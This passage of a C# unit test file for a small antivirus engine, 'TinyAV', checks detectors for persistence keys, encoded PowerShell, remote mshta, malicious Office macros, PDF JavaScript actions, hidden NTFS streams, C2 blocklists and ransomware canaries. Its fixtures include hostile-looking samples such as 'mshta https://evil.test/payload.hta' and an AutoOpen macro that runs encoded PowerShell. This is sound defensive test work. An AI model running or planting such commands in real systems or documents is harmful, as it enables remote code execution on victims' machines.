        Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Persistence, TinyAV.Core.Models.Severity.Critical, "Persistence.IFEO.SilentExit", @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe\MonitorProcess")));
        Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Persistence, TinyAV.Core.Models.Severity.Critical, "Persistence.AppInitDll", @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs")));
        Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Persistence, TinyAV.Core.Models.Severity.Suspicious, "Persistence.ShellExt.UnsignedUserDir", @"HKCU\Software\Classes\*\shellex\ContextMenuHandlers\BadHandler")));
    }

    [Fact]
    public void GroupC_Behavior_Canary_And_NetworkGuard()
    {
        var wl = new WhitelistManager();
        var ps = TinyAV.Core.Behavior.EtwBehaviorMonitor.AnalyzeCommandLine(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -enc SQBFAFgA", wl);
        Assert.NotNull(ps);
        Assert.Equal("Behavior.EncodedPowerShell", ps!.Name);

        var mshta = TinyAV.Core.Behavior.EtwBehaviorMonitor.AnalyzeCommandLine(@"C:\Windows\System32\mshta.exe", "mshta https://evil.test/payload.hta", wl);
        Assert.NotNull(mshta);
        Assert.Equal("Behavior.MshtaRemote", mshta!.Name);

        Assert.Null(TinyAV.Core.Behavior.EtwBehaviorMonitor.AnalyzeCommandLine(@"C:\Windows\System32\notepad.exe", "notepad readme.txt", wl));

        var root = Path.Combine(Path.GetTempPath(), "tav_gc_" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        try
        {
            File.WriteAllLines(Path.Combine(root, "c2_ips.txt"), new[] { "# comment", "198.51.100.42" });
            File.WriteAllLines(Path.Combine(root, "c2_domains.txt"), new[] { "# comment", "0.0.0.0 badc2.example" });
            var ng = new TinyAV.Core.Network.NetworkGuard(root);
            Assert.True(ng.IsBlockedIp("198.51.100.42"));
            Assert.False(ng.IsBlockedIp("8.8.8.8"));
            Assert.True(ng.IsBlockedDomain("sub.badc2.example"));
            Assert.False(ng.IsBlockedDomain("microsoft.com"));

            string? canaryHit = null;
            using var cg = new TinyAV.Core.Behavior.CanaryGuard(new[] { root });
            cg.Detected += d => canaryHit = d.Name;
            cg.Start();
            var canaryFile = Path.Combine(root, TinyAV.Core.Behavior.CanaryGuard.CanaryNames[0]);
            Assert.True(File.Exists(canaryFile));
            File.SetAttributes(canaryFile, FileAttributes.Normal);
            File.WriteAllText(canaryFile, "encrypted-by-ransomware");
            for (int i = 0; i < 20 && canaryHit == null; i++) Thread.Sleep(50);
            Assert.Equal("Ransomware.CanaryTampered", canaryHit);
            cg.Stop();
            Assert.False(File.Exists(canaryFile));
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void ReportExporter_GeneratesEncodedHtml_And_ContainmentIsSafe()
    {
        var root = Path.Combine(Path.GetTempPath(), "tav_rep_" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        try
        {
            var outHtml = Path.Combine(root, "report.html");
            var dets = new[]
            {
                new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Hash, TinyAV.Core.Models.Severity.Critical, "Malware.<X>", @"C:\bad\<script>.exe", "detail")
            };
            TinyAV.Core.Reporting.ReportExporter.ExportHtml(outHtml, "Custom Scan", 123, TimeSpan.FromSeconds(4.5), dets);
            var html = File.ReadAllText(outHtml);
            Assert.Contains("TinyAV", html);
            Assert.Contains("123", html);
            Assert.DoesNotContain("<script>.exe", html);
            Assert.Contains("&lt;script&gt;.exe", html);

            // Đảm bảo ProcessContainment không đụng tới chính process test hoặc System
            Assert.Empty(TinyAV.Core.Behavior.ProcessContainment.TrySuspendSuspicious(new WhitelistManager(), TimeSpan.FromMilliseconds(1)));

            // BrowserScanner nối NetworkGuard c2_domains.txt
            File.WriteAllLines(Path.Combine(root, "c2_domains.txt"), new[] { "badc2.example" });
            var bsWithNet = new BrowserScanner(AdwIndicators.Load(null), new TinyAV.Core.Network.NetworkGuard(root));
            Assert.Equal("sub.badc2.example", bsWithNet.MatchHijacker("https://sub.badc2.example/search"));
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void OfficeMacroScanner_Detects_And_SanitizesOpenXml()
    {
        var root = Path.Combine(Path.GetTempPath(), "tav_off_" + Guid.NewGuid().ToString("N"));
        var bkDir = Path.Combine(root, "bk");
        Directory.CreateDirectory(root);
        var docm = Path.Combine(root, "invoice.docm");
        try
        {
            using (var z = System.IO.Compression.ZipFile.Open(docm, System.IO.Compression.ZipArchiveMode.Create))
            {
                void WriteEntry(string name, string content)
                {
                    var e = z.CreateEntry(name);
                    using var sw = new StreamWriter(e.Open(), Encoding.UTF8);
                    sw.Write(content);
                }
                WriteEntry("[Content_Types].xml",
                    """<?xml version="1.0" encoding="utf-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/><Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>""");
                WriteEntry("word/_rels/document.xml.rels",
                    """<?xml version="1.0" encoding="utf-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/></Relationships>""");
                WriteEntry("word/document.xml", "<w:document>Important Contract</w:document>");
                WriteEntry("word/vbaProject.bin", "Sub AutoOpen(): CreateObject(\"WScript.Shell\").Run \"powershell -enc AAAA\": End Sub");
            }

            var scanner = new OfficeMacroScanner(new WhitelistManager());
            var hits = scanner.ScanFile(docm).ToList();
            Assert.Single(hits);
            Assert.Equal("Office.Macro.Suspicious", hits[0].Name);
            Assert.True(Remediator.CanHandle(hits[0]));

            var rr = new Remediator(bkDir).Fix(hits[0]);
            Assert.True(rr.Success);
            Assert.Empty(scanner.ScanFile(docm));
            Assert.Single(Directory.GetFiles(bkDir, "office_*"));

            using var cleanedZip = System.IO.Compression.ZipFile.OpenRead(docm);
            Assert.Null(cleanedZip.GetEntry("word/vbaProject.bin"));
            Assert.NotNull(cleanedZip.GetEntry("word/document.xml"));
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void AdsScanner_And_PdfScanner_Work()
    {
        var root = Path.Combine(Path.GetTempPath(), "tav_adspdf_" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        try
        {
            var pdfBad = Path.Combine(root, "invoice.pdf");
            File.WriteAllText(pdfBad, "%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.launchURL('https://evil.test')) >> >> endobj\n");
            var pdfHits = new PdfScanner(new WhitelistManager()).ScanFile(pdfBad).ToList();
            Assert.Single(pdfHits);
            Assert.Equal("PDF.SuspiciousAction", pdfHits[0].Name);

            var pdfClean = Path.Combine(root, "clean.pdf");
            File.WriteAllText(pdfClean, "%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n");
            Assert.Empty(new PdfScanner(new WhitelistManager()).ScanFile(pdfClean));

            // ADS + Zone.Identifier (trên NTFS)
            var note = Path.Combine(root, "note.txt");
            File.WriteAllText(note, "hello");
            try
            {
                File.WriteAllText(note + ":Zone.Identifier", "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://evil.example/drop.exe\r\n");
                File.WriteAllBytes(note + ":evil.exe", new byte[] { (byte)'M', (byte)'Z', 0x90, 0x00 });
            }
            catch { return; } // bỏ qua nếu filesystem không phải NTFS

            Assert.Equal("https://evil.example/drop.exe", AdsScanner.ReadZoneHostUrl(note));
            var adsHits = AdsScanner.ScanFile(note, new WhitelistManager()).ToList();
            Assert.Single(adsHits);
            Assert.Equal("ADS.HiddenPayload", adsHits[0].Name);
            Assert.True(Remediator.CanHandle(adsHits[0]));
            var rr = new Remediator(Path.Combine(root, "bk")).Fix(adsHits[0]);
            Assert.True(rr.Success);
            Assert.Empty(AdsScanner.ScanFile(note, new WhitelistManager()));
            Assert.True(File.Exists(note));
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void ProcessScanner_Includes_NonWindowsLoadedDlls()
    {
        var imgs = ProcessScanner.RunningImages();
        Assert.NotEmpty(imgs);
        Assert.Contains(imgs, p => p.EndsWith(".dll", StringComparison.OrdinalIgnoreCase));
        var winDir = Environment.GetFolderPath(Environment.SpecialFolder.Windows).TrimEnd('\\') + "\\";
        Assert.DoesNotContain(imgs, p => p.EndsWith(".dll", StringComparison.OrdinalIgnoreCase) && p.StartsWith(winDir, StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void BootSectorScanner_HandlesNullAndInvalidDeviceSafely()
    {
        Assert.Null(BootSectorScanner.ReadSector(@"\\.\NonExistentDrive_999"));
        Assert.Empty(BootSectorScanner.Scan(null));
    }

    [Fact]
    public void AppPaths_ResolvesHiddenWindowsFolder_And_ExplicitBaseDir()
    {
        var custom = Path.Combine(Path.GetTempPath(), "tav_ap_" + Guid.NewGuid().ToString("N"));
        try
        {
            Assert.Equal(custom, TinyAV.Core.AppPaths.ResolveDataDir(custom));
            var sysDir = TinyAV.Core.AppPaths.ResolveDataDir();
            Assert.True(Directory.Exists(sysDir));
            Assert.True(File.GetAttributes(sysDir).HasFlag(FileAttributes.Hidden));
        }
        finally { try { if (Directory.Exists(custom)) Directory.Delete(custom, true); } catch { } }
    }

    [Fact]
    public void AppLog_Writes_ChannelAndCombinedDailyLogs()
    {
        var root = Path.Combine(Path.GetTempPath(), "tav_log_" + Guid.NewGuid().ToString("N"));
        var prevDir = Path.GetDirectoryName(TinyAV.Core.AppLog.Dir);
        var prevChan = TinyAV.Core.AppLog.Channel;
        try
        {
            TinyAV.Core.AppLog.Configure("ui", root);
            TinyAV.Core.AppLog.Info("hello-log-test");

            Assert.Contains(Path.Combine("logs", "ui"), TinyAV.Core.AppLog.CurrentFile);
            Assert.Contains(Path.Combine("logs", "all"), TinyAV.Core.AppLog.CombinedFile);
            Assert.True(File.Exists(TinyAV.Core.AppLog.CurrentFile));
            Assert.True(File.Exists(TinyAV.Core.AppLog.CombinedFile));
            var txt = File.ReadAllText(TinyAV.Core.AppLog.CurrentFile);
            Assert.Contains("|ui]", txt);
            Assert.Contains("hello-log-test", txt);
        }
        finally
        {
            TinyAV.Core.AppLog.Configure(prevChan, prevDir);
            try { if (Directory.Exists(root)) Directory.Delete(root, true); } catch { }
        }
    }

    [Fact]
    public void ProcessNetInspector_FiltersLoopbackAndReturnsRunningProcesses()
    {
        Assert.False(ProcessNetInspector.IsExternalIp(System.Net.IPAddress.Loopback));
        Assert.False(ProcessNetInspector.IsExternalIp(System.Net.IPAddress.IPv6Loopback));
        Assert.False(ProcessNetInspector.IsExternalIp(System.Net.IPAddress.Any));
        Assert.True(ProcessNetInspector.IsExternalIp(System.Net.IPAddress.Parse("8.8.8.8")));

        var conns = ProcessNetInspector.GetExternalTcpConnections();
        Assert.DoesNotContain(conns, c => c.RemoteAddress == "127.0.0.1" || c.RemoteAddress == "::1" || c.RemotePort <= 0);

        var snap = ProcessNetInspector.Snapshot();
        var pid = System.Diagnostics.Process.GetCurrentProcess().Id;
        Assert.Contains(snap, e => e.Pid == pid);
    }

    [Fact]
    public void DbBuilder_ParsesThreatFoxCsv_And_ZipText_And_RemediatorHandlesPupShortcut()
    {
        var sha = new string('a', 64);
        var csv = $"# comment\n\"2026-12-15\",\"101\",\"{sha}\",\"sha256_hash\",\"payload\",\"LummaStealer\"\n";
        var parsed = DbBuilder.ParseThreatFoxCsv(csv).ToList();
        Assert.Single(parsed);
        Assert.Equal(sha, parsed[0].Sha256);
        Assert.Equal("LummaStealer", parsed[0].Family);

        using (var ms = new MemoryStream())
        {
            using (var zip = new System.IO.Compression.ZipArchive(ms, System.IO.Compression.ZipArchiveMode.Create, true))
            {
                var entry = zip.CreateEntry("full_sha256.txt");
                using var sw = new StreamWriter(entry.Open());
                sw.WriteLine(sha);
            }
            var txt = DbBuilder.ReadTextMaybeZip(ms.ToArray());
            Assert.Contains(sha, txt);
        }

        Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Persistence, TinyAV.Core.Models.Severity.Warning, "PUP.UninstallEntry", @"HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall\BadApp")));
        Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Browser, TinyAV.Core.Models.Severity.Warning, "Browser.HijackedShortcut", @"C:\Users\Public\Desktop\Chrome.lnk")));
    }

    [Fact]
    public void MemoryScanner_AutorunManager_And_SecurityHealthChecker_Work()
    {
        Assert.True(MemoryScanner.HasMzHeader(new byte[] { 0x4D, 0x5A, 0x90 }, 3));
        Assert.False(MemoryScanner.HasMzHeader(new byte[] { 0x90, 0x90, 0x90 }, 3));

        var autoruns = AutorunManager.ListAll();
        Assert.NotNull(autoruns);

        var health = SecurityHealthChecker.CheckAll();
        Assert.Equal(5, health.Count);
        Assert.Contains(health, h => h.Id == "UAC");
        Assert.Contains(health, h => h.Id == "SMBv1");
    }

    [Fact]
    public void QuarantineManager_ShredFile_DeletesReadOnlyFile()
    {
        var tmp = Path.Combine(Path.GetTempPath(), "tav_shred_" + Guid.NewGuid().ToString("N") + ".bin");
        File.WriteAllBytes(tmp, Encoding.UTF8.GetBytes("secret-payload-123456"));
        File.SetAttributes(tmp, FileAttributes.ReadOnly);
        TinyAV.Core.Quarantine.QuarantineManager.ShredFile(tmp);
        Assert.False(File.Exists(tmp));
    }
}
